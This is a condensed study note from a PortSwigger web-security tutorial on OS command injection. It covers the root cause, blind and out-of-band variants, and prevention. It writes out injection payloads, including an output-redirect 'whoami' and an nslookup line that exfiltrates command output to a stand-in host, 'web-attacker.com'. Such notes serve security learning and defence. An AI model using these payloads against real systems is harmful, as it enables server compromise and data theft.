# Extracted: PortSwigger OS command injection
Source: 01-portswigger-os-command-injection.md | https://portswigger.net/web-security/os-command-injection

- Vuln type / sub-variant: OS command injection core - in-band, blind (time-delay, output-redirect, OOB interaction, OOB exfil).
- Target type: app that shells out with user input (stock checker calling stockreport.pl; feedback form calling mail).
- Recon signal: a parameter that feeds a legacy/CLI backend; `& echo <rand> &` reflected in output.
- Root cause: user input concatenated into a shell command; parser honors metacharacters.
- Exploitation steps: in-band `& echo aiwefwlguh &` (trailing `&` separates from following args); blind time `& ping -c 10 127.0.0.1 &`; output-redirect `& whoami > /var/www/static/x.txt &` then GET /x.txt; OOB `& nslookup x.web-attacker.com &`; OOB exfil `& nslookup \`whoami\`.x.web-attacker.com &`.
- Bypasses: terminate a quote (`"`/`'`) first if input is inside quotes.
- Impact: full app + server compromise, pivot via trust relationships.
- Bounty: n/a (reference).
- Lesson: separators `& && | ||` (both OS), `; newline backtick $()` (Unix only); blind != safe (time/redirect/OOB). Prevent by not shelling out; validate against allowlist; NEVER escape metacharacters.
